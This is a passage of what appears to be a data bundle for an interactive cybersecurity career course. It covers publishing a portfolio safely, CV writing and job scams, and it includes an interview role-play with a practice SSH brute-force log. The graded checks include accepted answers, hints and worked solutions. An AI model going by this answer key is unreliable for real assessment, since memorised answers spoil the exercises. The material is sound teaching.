small"],correct:1,explanation:"An employer pays you, not the other way round. Passport photos before a contract and unknown programs are clear signs as well.",promptHtml:"Which sign shows most clearly that a job offer is a fraud?",optionsHtml:["The first interview is by video, and somebody from the team is there too","You shall pay something first","The job is in another city","The company is small"],explHtml:"An employer pays you, not the other way round. Passport photos before a contract and unknown programs are clear signs as well."}],groups:[{title:"May this go online?",checks:["may","secret","gone","lines","clean","readme"]},{title:"What do they want?",checks:["market","all","ad"]},{title:"The application",checks:["cv","view","scam"]}],walk:`<ol>
<li>Practice server: yes, after cleaning. Case at work: only with written permission. Neighbour: never.</li>
<li><code>grep -ri passw ~/portfolio</code>: notes/old-config.txt.</li>
<li><code>rm ~/portfolio/notes/old-config.txt</code></li>
<li><code>grep -ci harbourline ~/portfolio/analysis.md</code>: 2.</li>
<li>The two <code>sed</code> commands above.</li>
<li>A README.md with four headings.</li>
<li><code>grep -il linux ~/ads/*.txt | wc -l</code>: 3.</li>
<li>Every one of the six wants writing.</li>
<li>Advertisement: logs and writing are conditions, Python and cloud are wishes, five years and reachable at any time are questions, family and rock star say nothing.</li>
<li>CV: always the line with what, result and proof.</li>
<li>Tab <code>As others see it</code>.</li>
<li>The other offer is a fraud.</li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>What belongs into a portfolio, and what may never go there</li>
<li>To find and remove secrets and names</li>
<li>To write a CV with evidence instead of adjectives</li>
<li>To read an advertisement, and to recognise a false one</li>
</ul>
<h2 id="s-show-your-work">Show your work</h2>
<p>Everybody writes &quot;I know Linux&quot;. Hardly anybody shows it. A <strong>portfolio</strong> is a small collection of your own work that strangers may look at: two or three analyses, a script, a talk. On a website of your own or in a public Git repository. Three good pieces are better than twenty that are half finished.</p>
<p>For each piece, a stranger should find answers in one minute. These four headings are enough:</p>
<pre><code>## Question      What did I want to know?
## Method        How did I do it? So that somebody can repeat it
## Result        What came out?
## Limits        What do I not know? What would I do better next time?
</code></pre>
<p>The last one makes the difference. Whoever knows the limits of his work has understood it.</p>
<h2 id="s-may-i-publish-that">May I publish that?</h2>
<p>Three questions, in this order:</p>
<ol>
<li><strong>Was I allowed to do it?</strong> Own devices, labs, or written permission. If not, it is a crime, and publishing it makes it worse.</li>
<li><strong>To whom does it belong?</strong> What you do at work belongs to your employer. The story as well. Without written permission: no.</li>
<li><strong>What is in it that I have overlooked?</strong> Passwords, names, mail addresses, internal addresses, the name of a customer.</li>
</ol>
<p>If you publish a solution of a lab from somewhere else, read its rules first. Some do not want solutions to be public.</p>
<h2 id="s-finding-secrets">Finding secrets</h2>
<p>Search before you publish, never afterwards. <code>grep -r</code> goes through all folders, <code>-i</code> ignores big and small letters, <code>-l</code> shows only the file names:</p>
<pre><code>grep -ri &#39;passw\\|secret\\|token\\|key&#39; ~/portfolio
grep -rn &#39;10\\.20\\.&#39; ~/portfolio              internal addresses
grep -ci harbourline FILE                    in how many lines?
</code></pre>
<p>Then replace names by neutral ones, so that the text still makes sense:</p>
<pre><code>sed -i &#39;s/files01\\.harbourline\\.lab/server1/g; s/10\\.20\\.4\\./192.0.2./g&#39; FILE
sed -i &#39;s/tyler\\.marsh@[a-z.]*/user1/g&#39; FILE
</code></pre>
<p>(The addresses 192.0.2.0 to 192.0.2.255 are reserved for examples. They belong to nobody.)</p>
<p>What was online for five minutes counts as known. Programs look for passwords on public pages day and night. <strong>Deleting is not enough: change the password.</strong> And in Git, the old version stays in the history, as you know from the module about Git.</p>
<h2 id="s-a-cv-that-can-be-believed">A CV that can be believed</h2>
<p>Whoever reads applications has perhaps half a minute for each on the first round. Help him:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Weak</th>
<th>Strong</th>
</tr>
</thead>
<tbody><tr>
<td>Very good knowledge of log analysis</td>
<td>Analysed 4,212 lines of a log, found two attackers, script in the portfolio</td>
</tr>
<tr>
<td>Responsible for various tasks</td>
<td>Plan 40 departures a week with four departments</td>
</tr>
<tr>
<td>Dynamic team player</td>
<td>(leave it out)</td>
</tr>
<tr>
<td>9 of 10 points in Linux</td>
<td>Run a server since August, restored a backup</td>
</tr>
</tbody></table></div>
<p>The pattern is always the same: <strong>what did I do, with what, what came out, where can one see it.</strong></p>
<ul>
<li>One or two pages. The most important things at the top.</li>
<li>Use the words of the advertisement where they are true. Many companies let a program search first.</li>
<li>Other work counts. Planning, a cash desk, a shift in a hospital: reliability, calm, writing.</li>
<li>Say openly what you are learning at the moment.</li>
<li>Do not tell secrets of your employer. The next one thinks: soon ours.</li>
<li>What belongs to a CV differs between countries. In the UK and the US: no photo, no date of birth, nothing about your family.</li>
</ul>
<h2 id="s-reading-an-advertisement">Reading an advertisement</h2>
<p>Sort every line into one of five drawers:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Drawer</th>
<th>Signs</th>
</tr>
</thead>
<tbody><tr>
<td><strong>Condition</strong></td>
<td>&quot;you can&quot;, and without it the work is impossible</td>
</tr>
<tr>
<td><strong>Wish</strong></td>
<td>&quot;a plus&quot;, &quot;ideally&quot;, &quot;nice to have&quot;</td>
</tr>
<tr>
<td><strong>The work itself</strong></td>
<td>verbs: you sort, you write, you advise</td>
</tr>
<tr>
<td><strong>Ask about it</strong></td>
<td>five years of experience for a beginner, reachable at any time, no word about the working hours</td>
</tr>
<tr>
<td><strong>Says nothing</strong></td>
<td>rock star, family, dynamic</td>
</tr>
</tbody></table></div>
<p>If the conditions fit more or less, apply. And collect several advertisements: what do <em>many</em> companies want? That tells you more than a single one.</p>
<pre><code>grep -il python ~/ads/*.txt | wc -l         in how many files?
</code></pre>
<h2 id="s-false-offers">False offers</h2>
<p>People who look for a job are a good target. Signs of a fraud:</p>
<ul>
<li>You get the job without an interview.</li>
<li>You shall pay for something, or send a photo of your passport at once.</li>
<li>You shall start a program, &quot;for the test&quot;. Even experienced developers have been attacked in this way.</li>
<li>The domain of the sender is not the domain of the company.</li>
<li>Everything is very urgent.</li>
</ul>
<p>Look for the job on the real website of the company, and ask there.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.ncsc.gov.uk/guidance/suspicious-email-actions" target="_blank" rel="noopener noreferrer">NCSC: Phishing scams, how to spot and report them</a></li>
<li><a href="https://consumer.ftc.gov/articles/job-scams" target="_blank" rel="noopener noreferrer">FTC: Job scams</a></li>
<li><a href="https://www.nist.gov/itl/applied-cybersecurity/nice/nice-framework-resource-center" target="_blank" rel="noopener noreferrer">NIST: NICE Framework, resources for learners</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"14-interview",title:"The interview",summary:"Northgate Foods has invited Owen, and you practise with him. Prepare the stories, survive the question to which you do not know the answer, solve a small task on a real log, and ask good questions back.",track:"core",difficulty:"beginner",estimated_minutes:60,tags:["interview","star","soft skills","log analysis","communication","application"],objectives:["Prepare an interview with the help of the invitation and the company","Tell your own story in four parts","Answer honestly when you do not know something","Solve a practical task and explain your way","Ask questions that tell you whether the job fits you"],standards:{nist:["SP 800-181r1"],mitre_attack:["T1110.001","T1078"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["mailbox","talk","lanes","terminal","dossier","guide"],open:["mailbox"],banner:!1,notify:{title:"They have invited me!",body:"Owen: Thursday, eleven o'clock! I have not slept much. Can we practise it once? I will send you the invitation. You play me, and I listen to what you say.",icon:"mailbox"},files:[{path:"/home/learner/northgate/about.txt",age:3,content:`From the website of Northgate Foods

Fresh food for 212 shops in the north. Four cold stores, 1,400 people.
Since this year, security operations with its own team of seven, in Harbour Town.
`},{path:"/home/learner/northgate/news.txt",age:3,content:`From the local newspaper, 6 October 2026

Northgate Foods: false invoices caught in time

A fraud with changed bank accounts failed last week, because an employee called back.
"We want to notice such things earlier", says Alison Grey, head of the new
security operations. "That is why we are hiring."
`},{path:"/home/learner/test/README",age:0,content:`Practical task, 15 minutes. You may use every command and also look things up.

auth.log is from the server mail02, 17 November 2026.

1. Has somebody got in who should not have got in? From where, with which account, when?
2. Write your answer into answer.txt, as you would write it for the next shift.

The result is important to us, but your way is more important.
`},{path:"/home/learner/test/auth.log",age:1,content:`Nov 17 01:10:00 mail02 sshd[4104]: Failed password for invalid user admin from 203.0.113.9 port 57272 ssh2
Nov 17 01:10:47 mail02 sshd[4109]: Failed password for invalid user oracle from 203.0.113.9 port 48381 ssh2
Nov 17 01:11:34 mail02 sshd[4114]: Failed password for invalid user admin from 203.0.113.9 port 54737 ssh2
Nov 17 01:12:21 mail02 sshd[4121]: Failed password for invalid user ubuntu from 203.0.113.9 port 52998 ssh2
Nov 17 01:13:08 mail02 sshd[4125]: Failed password for invalid user admin from 203.0.113.9 port 48634 ssh2
Nov 17 01:13:55 mail02 sshd[4130]: Failed password for invalid user oracle from 203.0.113.9 port 51732 ssh2
Nov 17 01:14:42 mail02 sshd[4133]: Failed password for invalid user oracle from 203.0.113.9 port 56917 ssh2
Nov 17 01:15:29 mail02 sshd[4138]: Failed password for invalid user test from 203.0.113.9 port 58066 ssh2
Nov 17 01:16:16 mail02 sshd[4140]: Failed password for invalid user test from 203.0.113.9 port 40347 ssh2
Nov 17 01:17:03 mail02 sshd[4146]: Failed password for invalid user admin from 203.0.113.9 port 59491 ssh2
Nov 17 01:17:50 mail02 sshd[4151]: Failed password for invalid user admin from 203.0.113.9 port 42726 ssh2
Nov 17 01:18:37 mail02 sshd[4158]: Failed password for invalid user test from 203.0.113.9 port 52513 ssh2
Nov 17 01:19:24 mail02 sshd[4160]: Failed password for invalid user guest from 203.0.113.9 port 54373 ssh2
Nov 17 01:20:11 mail02 sshd[4166]: Failed password for invalid user admin from 203.0.113.9 port 58965 ssh2
Nov 17 01:20:58 mail02 sshd[4174]: Failed password for invalid user test from 203.0.113.9 port 43102 ssh2
Nov 17 01:21:45 mail02 sshd[4179]: Failed password for invalid user guest from 203.0.113.9 port 46351 ssh2
Nov 17 01:22:32 mail02 sshd[4187]: Failed password for invalid user ubuntu from 203.0.113.9 port 47149 ssh2
Nov 17 01:23:19 mail02 sshd[4192]: Failed password for invalid user oracle from 203.0.113.9 port 56399 ssh2
Nov 17 01:24:06 mail02 sshd[4194]: Failed password for invalid user admin from 203.0.113.9 port 43970 ssh2
Nov 17 01:24:53 mail02 sshd[4196]: Failed password for invalid user oracle from 203.0.113.9 port 49196 ssh2
Nov 17 01:25:40 mail02 sshd[4203]: Failed password for invalid user admin from 203.0.113.9 port 45299 ssh2
Nov 17 01:26:27 mail02 sshd[4205]: Failed password for invalid user admin from 203.0.113.9 port 57228 ssh2
Nov 17 01:27:14 mail02 sshd[4208]: Failed password for invalid user ubuntu from 203.0.113.9 port 55742 ssh2
Nov 17 01:28:01 mail02 sshd[4216]: Failed password for invalid user guest from 203.0.113.9 port 52671 ssh2
Nov 17 01:28:48 mail02 sshd[4224]: Failed password for invalid user oracle from 203.0.113.9 port 55888 ssh2
Nov 17 01:29:35 mail02 sshd[4226]: Failed password for invalid user ubuntu from 203.0.113.9 port 53686 ssh2
Nov 17 01:30:22 mail02 sshd[4233]: Failed password for invalid user oracle from 203.0.113.9 port 55549 ssh2
Nov 17 01:31:09 mail02 sshd[4241]: Failed password for invalid user test from 203.0.113.9 port 54720 ssh2
Nov 17 01:31:56 mail02 sshd[4244]: Failed password for invalid user admin from 203.0.113.9 port 58648 ssh2
Nov 17 01:32:43 mail02 sshd[4252]: Failed password for invalid user ubuntu from 203.0.113.9 port 48742 ssh2
Nov 17 01:33:30 mail02 sshd[4259]: Failed password for invalid user admin from 203.0.113.9 port 53293 ssh2
Nov 17 01:34:17 mail02 sshd[4265]: Failed password for invalid user admin from 203.0.113.9 port 51386 ssh2
Nov 17 01:35:04 mail02 sshd[4271]: Failed password for invalid user ubuntu from 203.0.113.9 port 48635 ssh2
Nov 17 01:35:51 mail02 sshd[4275]: Failed password for invalid user oracle from 203.0.113.9 port 57369 ssh2
Nov 17 01:36:38 mail02 sshd[4283]: Failed password for invalid user admin from 203.0.113.9 port 58346 ssh2
Nov 17 01:37:25 mail02 sshd[4290]: Failed password for invalid user oracle from 203.0.113.9 port 43124 ssh2
Nov 17 01:38:12 mail02 sshd[4294]: Failed password for invalid user admin from 203.0.113.9 port 41139 ssh2
Nov 17 01:38:59 mail02 sshd[4295]: Failed password for invalid user oracle from 203.0.113.9 port 40825 ssh2
Nov 17 03:22:00 mail02 sshd[4304]: Failed password for backup from 198.51.100.140 port 59203 ssh2
Nov 17 03:22:50 mail02 sshd[4313]: Failed password for backup from 198.51.100.140 port 49259 ssh2
Nov 17 03:23:40 mail02 sshd[4318]: Failed password for backup from 198.51.100.140 port 51739 ssh2
Nov 17 03:24:30 mail02 sshd[4319]: Failed password for backup from 198.51.100.140 port 43728 ssh2
Nov 17 03:25:20 mail02 sshd[4323]: Failed password for backup from 198.51.100.140 port 44790 ssh2
Nov 17 03:26:10 mail02 sshd[4327]: Failed password for backup from 198.51.100.140 port 40058 ssh2
Nov 17 03:27:00 mail02 sshd[4336]: Failed password for backup from 198.51.100.140 port 48201 ssh2
Nov 17 03:27:50 mail02 sshd[4339]: Failed password for backup from 198.51.100.140 port 48668 ssh2
Nov 17 03:28:40 mail02 sshd[4343]: Failed password for backup from 198.51.100.140 port 48146 ssh2
Nov 17 03:29:30 mail02 sshd[4349]: Failed password for backup from 198.51.100.140 port 59789 ssh2
Nov 17 03:30:20 mail02 sshd[4355]: Failed password for backup from 198.51.100.140 port 49547 ssh2
Nov 17 03:31:10 mail02 sshd[4364]: Failed password for backup from 198.51.100.140 port 41033 ssh2
Nov 17 03:32:00 mail02 sshd[4367]: Failed password for backup from 198.51.100.140 port 59524 ssh2
Nov 17 03:32:50 mail02 sshd[4371]: Failed password for backup from 198.51.100.140 port 56651 ssh2
Nov 17 03:33:40 mail02 sshd[4379]: Failed password for backup from 198.51.100.140 port 52008 ssh2
Nov 17 03:34:30 mail02 sshd[4383]: Failed password for backup from 198.51.100.140 port 52586 ssh2
Nov 17 03:35:20 mail02 sshd[4392]: Failed password for backup from 198.51.100.140 port 52715 ssh2
Nov 17 03:36:10 mail02 sshd[4398]: Failed password for backup from 198.51.100.140 port 58141 ssh2
Nov 17 03:37:00 mail02 sshd[4399]: Failed password for backup from 198.51.100.140 port 55989 ssh2
Nov 17 03:37:50 mail02 sshd[4406]: Failed password for backup from 198.51.100.140 port 48103 ssh2
Nov 17 03:38:40 mail02 sshd[4412]: Failed password for backup from 198.51.100.140 port 55365 ssh2
Nov 17 03:39:30 mail02 sshd[4417]: Failed password for backup from 198.51.100.140 port 42936 ssh2
Nov 17 03:40:20 mail02 sshd[4420]: Failed password for backup from 198.51.100.140 port 43383 ssh2
Nov 17 03:41:33 mail02 sshd[4424]: Accepted password for backup from 198.51.100.140 port 51822 ssh2
Nov 17 06:58:04 mail02 sshd[4428]: Accepted publickey for alison from 10.8.0.21 port 44608 ssh2: ED25519 SHA256:q8Zr...
Nov 17 07:30:00 mail02 sshd[4433]: Failed password for peter from 10.8.0.34 port 50112 ssh2
Nov 17 07:31:32 mail02 sshd[4436]: Accepted publickey for peter from 10.8.0.34 port 54659 ssh2: ED25519 SHA256:Lm4t...
Nov 17 09:02:35 mail02 sshd[4437]: Accepted publickey for alison from 10.8.0.21 port 52468 ssh2: ED25519 SHA256:q8Zr...
Nov 17 13:44:07 mail02 sshd[4443]: Accepted publickey for peter from 10.8.0.34 port 48414 ssh2: ED25519 SHA256:Lm4t...
Nov 17 17:12:35 mail02 sshd[4450]: Accepted publickey for alison from 10.8.0.21 port 53926 ssh2: ED25519 SHA256:q8Zr...
`}],risk:{mail:{external:!0,messages:[{id:"invite",name:"Alison Grey",addr:"alison.grey@northgate-foods.example",ip:"192.0.2.74",date:"Tue 17 Nov 2026 16:20",subject:"Invitation: Junior Security Analyst",why:"This mail is genuine. It is the domain that Northgate has always used.",body:`Hello Owen,

thank you for your application. The restore test made me smile. We would like to meet you:

**Thursday, 26 November, 11:00, about 90 minutes**, at the cold store 2, Harbour Town.

- 15 minutes with Judith from personnel
- 45 minutes with me and Peter, one of our analysts. There will be a **small task on the computer**. You may use what you want
- after that, time for your questions

Please bring nothing except yourself. If you need anything so that you can take part well, tell me.

Alison Grey`},{id:"result",name:"Judith Lane",addr:"judith.lane@northgate-foods.example",ip:"192.0.2.74",date:"Thu 10 Dec 2026 15:05",after:"talk.end == done",subject:"Your application",why:"This mail is genuine.",body:`Hello Owen,

thank you for the good conversation. This time, we have chosen another person, who has already worked in a team with shifts.

We liked your analysis and the way in which you explained it. In spring we will be looking again.

Judith Lane`,replies:[{id:"angry",label:"I do not understand this decision",text:"I do not understand this. I was certainly better. Please tell me the name of the other person.",then:"Judith does not answer any more."},{id:"feedback",label:"Thank you, and one question",text:"Thank you for telling me quickly. May I ask for one thing that I should work on until spring? I would like to apply again.",then:"Alison: Gladly. Your analysis was strong. Practise saying your steps aloud while you work. And come to our open day in January."},{id:"silent",label:"No answer",text:"(You do not answer.)",then:"Nothing happens. In spring, nobody remembers."}]}]}},frames:{resume:{end:{set:{"talk.end":"done"}}},lanes:[{id:"star",title:"One story in four parts",lead:'The question will come: "Tell us about a difficult situation at work." Owen has the failure of the mail service in September. Bring his sentences into order.',cols:[{id:"s",t:"Situation",sub:"Where and when? Two sentences"},{id:"t",t:"Task",sub:"What was up to you?"},{id:"a",t:"Action",sub:"What did YOU do?"},{id:"r",t:"Result",sub:"What came out? What did you learn?"},{id:"x",t:"Leave out",sub:"Helps nobody"}],count:!1,cards:[{id:"s1",t:"In September the mail service behaved strangely, and our administrator was on holiday.",want:"s",no:"This is where the story begins."},{id:"t1",t:"Nobody else was there who could judge whether it was serious.",want:["t","s"],no:"What made it your task?"},{id:"a1",t:"I called him at once, and told him what I saw.",want:"a",no:"This is something that he did."},{id:"a2",t:"I wrote down the times, and changed nothing.",want:"a",no:"Doing nothing on purpose is an action too."},{id:"r1",t:"He found the cause within an hour, because he had the times.",want:"r",no:"What came out of it?"},{id:"r2",t:"Since then I have a list of whom to call for what.",want:"r",no:"This is what remained, and what he learned."},{id:"x1",t:"The colleague from accounting is always so slow, by the way.",want:"x",no:"Does this say anything good about anybody?"},{id:"x2",t:"I am not sure whether that was a good example, sorry.",want:"x",no:"He makes his own story smaller."}]},{id:"ask",title:"Your questions",lead:'At the end they ask: "What would you like to know?" Nine questions. Which ones do you ask on this day?',cols:[{id:"now",t:"Ask it now",sub:"It tells you something, and shows interest"},{id:"later",t:"Later",sub:"When there is an offer"},{id:"no",t:"Not like this",sub:"It stands on their website","or it hurts you":null}],count:!1,cards:[{id:"week",t:"What does a normal shift look like?",want:"now",no:"It is the best question of all."},{id:"learn",t:"Who will teach me in the first three months?",want:"now",no:"For a beginner, this decides everything."},{id:"bad",t:"What was the last bad day, and what did you change after it?",want:"now",no:"The answer tells you how they deal with mistakes."},{id:"good",t:"How will you know after half a year that I was the right person?",want:"now",no:"So you learn what they really expect."},{id:"money",t:"How is the weekend work paid, exactly?",want:["later","now"],no:"An important question. But with an offer on the table, you have a better place for it."},{id:"hol",t:"Can I take three weeks of holiday in the summer?",want:"later",no:"Quite allowed. When they want you, it is easy to answer."},{id:"what",t:"What does your company do?",want:"no",no:"It stands on the first page of their website."},{id:"boss",t:"How long does it take until I am the boss here?",want:"no",no:"First show that you can do a shift."},{id:"other",t:"Is it true that your firewall is old? I have looked at it from outside.",want:"no",no:"He has scanned them without permission, and tells them so."}]}],talk:{scenes:[{id:"hr",title:"1 Personnel",with:"Judith, personnel",role:"You are Owen. With",clock:"11:00",intro:"A small room at the cold store. Water is on the table. Judith smiles, and has your CV in front of her.",pass:1,done:{title:"11:15",clean:'Judith writes: "Knows why he is here. Honest. Talks well about others." Then she fetches Alison and Peter.',weak:"Judith writes a question mark on the page. Try it again: concrete, honest, and never bad words about others."},nodes:{you:{say:"Tell me something about yourself.",options:[{id:"life",t:"I was born in Harbour Town, then I went to school there, then I had a dog ...",good:!1,mins:6,to:"why",why:"She wants to know why you are sitting here. That begins with today, not with the dog."},{id:"short",t:"I plan departures at a shipping company. For a year I have been learning security in the evenings, and I like most to read logs. That is why I am here.",good:!0,mins:2,to:"why",say:"That was short and clear. Tell me more about the logs in a moment.",why:"Today, the way here, the reason. One minute is enough."},{id:"cv",t:"It is all in my CV.",good:!1,mins:1,to:"why",why:"True. But she has asked you, because she wants to hear you speak."}]},why:{say:"Why us?",options:[{id:"near",t:"It is near my flat, and I need to get out of my job.",good:!1,mins:1,to:"leave",why:"Honest, but it says nothing about them. Any other company nearby would do as well."},{id:"best",t:"You are the best company in the world.",good:!1,mins:1,to:"leave",why:"She knows that you do not believe that yourself."},{id:"news",t:"I read in the newspaper that somebody called back and stopped a false invoice. I would like to work where such things are noticed. And your team is new, so one can still build something.",good:!0,mins:2,to:"leave",say:"Oh, you have read that! That was my colleague at the next desk.",why:"Ten minutes of preparation, and you are the only one today who knows it."}]},leave:{say:"Why do you want to leave Harbourline?",options:[{id:"go",t:"I like it there, and I have learned a lot. But there is no job in security there. I want to do full-time what I do in the evenings.",good:!0,mins:1,to:"weak",why:"Towards something, not away from something."},{id:"chaos",t:"Between us: it is chaos there. The administrator makes mistakes, and last week they were even attacked.",good:!1,mins:3,to:"weak",why:"In two sentences you have spoken badly about colleagues and told a secret. She thinks: what will he say about us?"}]},weak:{say:"What are you not good at?",options:[{id:"perfect",t:"I am too perfect.",good:!1,mins:1,why:"She has heard that four times this week."},{id:"net",t:"I still know too little about network traffic. I noticed that when I looked at my own server. Since November I practise it, and until 20 December I want to be able to explain a sign-in.",good:!0,mins:2,say:"Thank you. That was an answer.",why:"A real gap, how you noticed it, and what you do about it."},{id:"all",t:"To be honest, many things. I do not know whether I am good enough.",good:!1,mins:1,why:"She asked for one thing, and you doubt everything. They have invited you because of your work."}]}}},{id:"tech",title:"2 The team",with:"Alison and Peter",role:"You are Owen. With",clock:"11:15",intro:"Alison leads the team. Peter has worked in the early shift for two years. The computer for the task is already running.",pass:1,done:{title:"11:40",clean:'Peter whispers to Alison: "He says how he comes to it. I like that." Now they show you the task on the computer.',weak:"Peter looks at Alison. Try it again: think aloud, say what you do not know, and never invent anything."},nodes:{story:{who:"Alison",say:"Your analysis of the sign-ins. How did you do it?",options:[{id:"tool",t:"With grep.",good:!1,mins:1,to:"alarm",why:"Right, and over after two words. They want to follow your thoughts."},{id:"steps",t:"I first asked what is normal: who signs in, and when? Then I counted the failures for each address. Two stood out. And 32 came from the office, so I asked. It was a printer.",good:!0,mins:4,to:"alarm",say:'Why did you ask, and not just write "attack from inside"?',why:"Question, way, result, and a doubt that you followed up."},{id:"tale",t:"Well, I stopped a large attack there.",good:!1,mins:2,to:"alarm",why:"You analysed a log of a practice server. If they ask once more, it falls apart."}]},alarm:{who:"Peter",say:"Imagine: 23 failed sign-ins for one account, then one success, all from the same address, at night. What do you think, what do you do?",options:[{id:"del",t:"I delete the account.",good:!1,mins:1,to:"know",why:"Quick, but you lose traces, and perhaps you stop an important program."},{id:"sure",t:"That is certainly a hacker from abroad.",good:!1,mins:1,to:"know",why:"Perhaps. But you know neither where he is nor who he is."},{id:"think",t:"It looks like a guessed password. I would check whose account it is, whether the address is known, and what happened after the success. Then I follow the plan and inform somebody, because a success is no longer a small thing.",good:!0,mins:3,to:"know",say:"And in which order?",why:"A guess with a reason, three checks, and then the plan."}]},know:{who:"Peter",say:"What is Kerberoasting?",options:[{id:"make",t:"That is when somebody overheats the server with too many requests.",good:!1,mins:1,to:"wifi",why:"Invented. Peter knows it, and now he doubts all your other answers as well."},{id:"honest",t:"I do not know it. I know that Kerberos is the sign-in of Windows domains, so I guess it is an attack on that. I would look it up in ATT&CK, and then see what it leaves in the log.",good:!0,mins:2,to:"wifi",say:"Good way. It is about the passwords of service accounts. You will learn it here.",why:"Say it, bring what you do know, and show how you find out. Nobody expects a beginner to know everything."},{id:"no",t:"No idea.",good:!1,mins:1,to:"wifi",why:"Honest, and still a door that you have closed. Show how you would find out."}]},wifi:{who:"Alison",say:"Last question. Could you get into the Wi-Fi of the shop across the street?",options:[{id:"show",t:"Probably. Shall I try it?",good:!1,mins:1,why:"A test, and you have failed it. Without permission of the shop, the answer is always no."},{id:"perm",t:"I would not touch it without a written permission of the shop. In my own network I have tried how a weak password falls.",good:!0,mins:1,say:"Exactly. Thank you.",why:"In this work, people get great rights. So they ask whether you know the limit."},{id:"offended",t:"What do you think of me?",good:!1,mins:1,why:"The question was not meant badly. It is asked of everybody."}]}}},{id:"end",title:"3 The end",with:"Alison and Judith",role:"You are Owen. With",clock:"12:10",intro:"The task is done, your questions have been answered. Everybody is a little tired. Now the last five minutes.",pass:0,done:{title:"12:20",clean:"You leave, breathe out, and write down in the café which questions were asked. That is your preparation for the next time, wherever it will be.",weak:"Not quite. Stay friendly, stay clear, and take the time that you need. Try it again."},nodes:{child:{who:"Judith",say:"And in private ... are you planning a family soon?",options:[{id:"tell",t:"Yes, next year probably.",good:!1,mins:1,to:"task",why:"You may say it if you want to. But it has nothing to do with the job, and it must not play a role."},{id:"kind",t:"I would like to stay with the job. The shifts from February are no problem for me.",good:!0,mins:1,to:"task",say:"Of course. Excuse me, that did not belong here.",why:"Friendly, clear, and back to the work. In many countries, decisions because of such questions are forbidden."},{id:"sue",t:"That is illegal! You will hear from my lawyer!",good:!1,mins:1,to:"task",why:"You may be annoyed. But try the friendly way first. If they insist, you know enough about them."}]},task:{who:"Alison",say:"If we make you an offer: could you say yes today?",options:[{id:"yes",t:"Yes, whatever it is!",good:!1,mins:1,why:"You do not know the contract yet. Joy is fine, signing blindly is not."},{id:"time",t:"I would be very happy. When I have it in writing, I will read it and answer within three days.",good:!0,mins:1,say:"That is how we do it.",why:"Friendly, with interest, and with a clear time."},{id:"play",t:"I have five other offers, you must hurry.",good:!1,mins:1,why:"If it is not true, it comes out. If it is true, one says it in another way."}]}}}]}}},checks:[{id:"read",title:"Read the invitation in the **Mailbox**. How many minutes will the whole appointment take?",type:"answer_submitted",prompt:"Minutes",accept:["90","90 minutes"],see:{t:"One evening of preparation",id:"s-one-evening-of-preparation"},near:[{k:"ans",v:"60",html:"These are the first two parts. After that there is time for questions."},{k:"ans",v:"45",html:"This is the part with the team."}],hints:["The mail is from Alison Grey.","Add up the parts, or read the line in bold.","<strong>90</strong> minutes: 15 with personnel, 45 with the team, and then his questions."],learnHtml:"Owen has read the invitation six times, but only the day and the hour. There is much more in it: who will be there, what will happen, and even an offer of help. Read it for him, slowly.",answer:{v:"90"},titleHtml:"Read the invitation in the <strong>Mailbox</strong>. How many minutes will the whole appointment take?"},{id:"news",title:"Prepare yourself: the folder `~/northgate` has two texts about the company. What did they catch in time?",type:"answer_submitted",prompt:"Two words",accept:["false invoices","false invoice","a false invoice","a fraud with changed bank accounts","invoice fraud","fraud"],see:{t:"One evening of preparation",id:"s-one-evening-of-preparation"},near:[{k:"prog",name:"cat"}],hints:["<code>cat ~/northgate/*.txt</code>","The newspaper has a story from October.","They caught <strong>false invoices</strong>, because an employee called back."],learnHtml:"Most candidates only know the name of the company. Ten minutes of reading are enough to be different. Two short texts are in the folder. Look for something that has to do with this job, and that you can mention.",answer:{v:"false invoices"},titleHtml:"Prepare yourself: the folder <code>~/northgate</code> has two texts about the company. What did they catch in time?"},{id:"star",title:"Put the best story of Owen into four parts, on the **Sorting Board**. Two sentences do not belong in it",type:"simulated_state",condition:"lane.star == ok",see:{t:"A story in four parts",id:"s-a-story-in-four-parts"},near:[{k:"if",cond:"lane.star.n >= 6",html:"Nearly. Look at the red cards."}],hints:["What was the situation? Why was it up to him? What did HE do? What came out of it?","Bad words about others, and doubts about one&#39;s own story, go into the last column.","Situation: September. Task: nobody else. Action: called, wrote down. Result: within an hour, a list. Leave out: accounting, sorry."],learnHtml:"&quot;Tell us about a difficult situation.&quot; Owen has a good story, but he always begins in the middle and excuses himself at the end. Sort his sentences. Two of them should better stay at home.",answer:{steps:["Situation: September.","Task: nobody else.","Action: called, wrote down.","Result: within an hour, a list.","Leave out: accounting, sorry."]},titleHtml:"Put the best story of Owen into four parts, on the <strong>Sorting Board</strong>. Two sentences do not belong in it"},{id:"hr",title:"The first quarter of an hour: talk with Judith from personnel, in **Talk**",type:"simulated_state",condition:"talk.hr == done && talk.hr.result ~ /clean|fine/",see:{t:"What they want to find out",id:"s-what-they-want-to-find-out"},near:[{k:"if",cond:"talk.hr.result == weak",html:"Too many weak answers. Press <code>Start again</code>, and read the reasons."},{k:"if",cond:"talk.hr.bad >= 1",html:"One weak answer is allowed. Think of what she writes on her page."}],hints:["Short, concrete, and with a reason. Did you read something about the company?","Never speak badly about others. And a real weakness comes with what you do about it.","&quot;I plan departures ...&quot;, &quot;I read in the newspaper ...&quot;, &quot;I like it there ...&quot;, &quot;I still know too little about network traffic&quot;."],learnHtml:"You are Owen now. Judith asks four questions, and all four come in nearly every interview. For each answer you see what she thinks about it. One weak answer is allowed.",answer:{steps:["&quot;I plan departures ...&quot;, &quot;I read in the newspaper ...&quot;, &quot;I like it there ...&quot;, &quot;I still know too little about network traffic&quot;."]},titleHtml:"The first quarter of an hour: talk with Judith from personnel, in <strong>Talk</strong>"},{id:"tech",title:"Now the team: Alison and Peter",type:"simulated_state",condition:"talk.tech == done && talk.tech.result ~ /clean|fine/",see:{t:"When you do not know it",id:"s-when-you-do-not-know-it"},near:[{k:"if",cond:"talk.tech.result == weak",html:"Too many weak answers. Press <code>Start again</code>."},{k:"if",cond:"talk.tech.know == make",html:"Never invent something. Peter knows the answer."}],hints:["Tell your steps, not only the result.","With the unknown word: say that you do not know it, say what is near it, say how you would find out.","&quot;I first asked what is normal ...&quot;, &quot;It looks like a guessed password ...&quot;, &quot;I do not know it. I know that Kerberos ...&quot;, &quot;I would not touch it without a written permission&quot;."],learnHtml:"Now it gets technical. But look at what is really tested here: 